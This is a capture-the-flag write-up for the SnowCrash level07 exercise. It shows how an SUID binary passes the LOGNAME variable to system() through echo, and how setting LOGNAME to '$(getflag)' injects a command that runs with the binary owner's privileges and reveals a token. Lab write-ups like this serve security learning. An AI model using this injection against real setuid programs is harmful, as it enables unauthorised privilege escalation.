# Level07

```c
level07@SnowCrash:~$ ls -la
total 24
dr-x------ 1 level07 level07  120 Mar  5  2016 .
d--x--x--x 1 root    users    340 Aug 30  2015 ..
-r-x------ 1 level07 level07  220 Apr  3  2012 .bash_logout
-r-x------ 1 level07 level07 3518 Aug 30  2015 .bashrc
-rwsr-sr-x 1 flag07  level07 8805 Mar  5  2016 level07
-r-x------ 1 level07 level07  675 Apr  3  2012 .profile
```
We find a binary file set with SUID, we try to execute it
```c
level07@SnowCrash:~$ ./level07 
level07
```
It prints 'Level07' so we try to look what happens in this binary by using strings command:
> The strings command looks for printable strings in a file.
```
level07@SnowCrash:~$ strings level07 
...
getenv
setresuid
system
getegid
geteuid
__libc_start_main
GLIBC_2.0
PTRh 
UWVS
[^_]
LOGNAME
/bin/echo %s 
...
```
We can see that the binary calls the getenv function, and that key word 'LOGNAME' before calling 'echo' for printing.\
So we print all environment variables:
```
level07@SnowCrash:~$ env
SHELL=/bin/bash
TERM=xterm-256color
SSH_CLIENT=10.0.2.2 50618 4242
SSH_TTY=/dev/pts/0
USER=level07
LS_COLORS=rs=0:di=01;34:ln=01;36:mh=00:pi=40;33:so=01;35:do=01;35:bd=40;33;01:cd=40;33;01:or=40;31;01:su=37;41:sg=30;43:ca=30;41:tw=30;42:ow=34;42:st=37;44:ex=01;32:*.tar=01;31:*.tgz=01;31:*.arj=01;31:*.taz=01;31:*.lzh=01;31:*.lzma=01;31:*.tlz=01;31:*.txz=01;31:*.zip=01;31:*.z=01;31:*.Z=01;31:*.dz=01;31:*.gz=01;31:*.lz=01;31:*.xz=01;31:*.bz2=01;31:*.bz=01;31:*.tbz=01;31:*.tbz2=01;31:*.tz=01;31:*.deb=01;31:*.rpm=01;31:*.jar=01;31:*.war=01;31:*.ear=01;31:*.sar=01;31:*.rar=01;31:*.ace=01;31:*.zoo=01;31:*.cpio=01;31:*.7z=01;31:*.rz=01;31:*.jpg=01;35:*.jpeg=01;35:*.gif=01;35:*.bmp=01;35:*.pbm=01;35:*.pgm=01;35:*.ppm=01;35:*.tga=01;35:*.xbm=01;35:*.xpm=01;35:*.tif=01;35:*.tiff=01;35:*.png=01;35:*.svg=01;35:*.svgz=01;35:*.mng=01;35:*.pcx=01;35:*.mov=01;35:*.mpg=01;35:*.mpeg=01;35:*.m2v=01;35:*.mkv=01;35:*.webm=01;35:*.ogm=01;35:*.mp4=01;35:*.m4v=01;35:*.mp4v=01;35:*.vob=01;35:*.qt=01;35:*.nuv=01;35:*.wmv=01;35:*.asf=01;35:*.rm=01;35:*.rmvb=01;35:*.flc=01;35:*.avi=01;35:*.fli=01;35:*.flv=01;35:*.gl=01;35:*.dl=01;35:*.xcf=01;35:*.xwd=01;35:*.yuv=01;35:*.cgm=01;35:*.emf=01;35:*.axv=01;35:*.anx=01;35:*.ogv=01;35:*.ogx=01;35:*.aac=00;36:*.au=00;36:*.flac=00;36:*.mid=00;36:*.midi=00;36:*.mka=00;36:*.mp3=00;36:*.mpc=00;36:*.ogg=00;36:*.ra=00;36:*.wav=00;36:*.axa=00;36:*.oga=00;36:*.spx=00;36:*.xspf=00;36:
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games
MAIL=/var/mail/level07
PWD=/home/user/level07
LANG=en_US.UTF-8
HOME=/home/user/level07
SHLVL=4
LOGNAME=level07
SSH_CONNECTION=10.0.2.2 50618 10.0.2.15 4242
LESSOPEN=| /usr/bin/lesspipe %s
LESSCLOSE=/usr/bin/lesspipe %s %s
OLDPWD=/home/user/level06
_=/usr/bin/env
```
We can see that the environment variable 'LOGNAME' exists and is setted to 'level07'. That's why the binary printed 'level07'.\
By knowing that, we change the value of 'LOGNAME' to a command substitution:
```
level07@SnowCrash:~$ export LOGNAME='$(getflag)'
level07@SnowCrash:~$ env | grep LOGNAME
LOGNAME=$(getflag)
```
And now we can execute the binary file:
```
level07@SnowCrash:~$ ./level07 

Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
```